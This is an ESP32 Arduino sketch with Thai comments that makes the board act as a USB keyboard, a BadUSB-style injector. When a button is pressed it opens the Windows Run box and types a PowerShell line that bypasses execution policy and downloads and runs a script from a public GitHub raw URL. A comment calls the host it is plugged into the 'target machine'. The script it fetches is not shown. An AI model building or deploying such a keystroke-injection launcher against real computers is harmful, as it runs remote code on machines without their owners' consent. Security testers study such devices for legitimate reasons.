#include "USB.h"
#include "USBHIDKeyboard.h"

#define RGB_PIN    48   // DevKitC-1 v1.1 ใช้ 38
#define ARM_BUTTON 0    // ปุ่ม BOOT

// แก้เป็น repo ของตัวเอง (ต้องเป็น public repo)
#define SCRIPT_URL "https://raw.githubusercontent.com/KittipoomNaknut/Naknut-Service/main/scripts/intro.ps1"

// ช่อง Win+R รับได้ไม่เกิน 259 ตัวอักษร: บรรทัดนี้ต้องสั้นกว่านั้น
const char RUN_LINE[] =
  "powershell -nop -ep bypass -w maximized -c \""
  "[Net.ServicePointManager]::SecurityProtocol='Tls12';"
  "irm '" SCRIPT_URL "'|iex\"";

USBHIDKeyboard Keyboard;

void setColor(uint8_t r, uint8_t g, uint8_t b) {
  rgbLedWrite(RGB_PIN, r / 6, g / 6, b / 6);
}

void runLauncher() {
  setColor(255, 120, 0);                 // ORANGE: เปิด Run
  Keyboard.press(KEY_LEFT_GUI); Keyboard.press('r');
  delay(50); Keyboard.releaseAll();
  delay(800);

  setColor(150, 0, 255);                 // PURPLE: พิมพ์บรรทัดเดียว
  Keyboard.println(RUN_LINE);

  setColor(0, 255, 0);                   // GREEN: เครื่องเป้าหมายรับช่วงต่อ
}

void setup() {
  static_assert(sizeof(RUN_LINE) - 1 < 259, "RUN_LINE too long for Win+R");
  pinMode(ARM_BUTTON, INPUT_PULLUP);
  setColor(0, 0, 255);
  Keyboard.begin();
  USB.begin();
  delay(2000);
  setColor(255, 255, 255);               // WHITE: armed
}

void loop() {
  static bool done = false;
  if (!done && digitalRead(ARM_BUTTON) == LOW) {
    delay(30);
    if (digitalRead(ARM_BUTTON) == LOW) { runLauncher(); done = true; }
  }
}
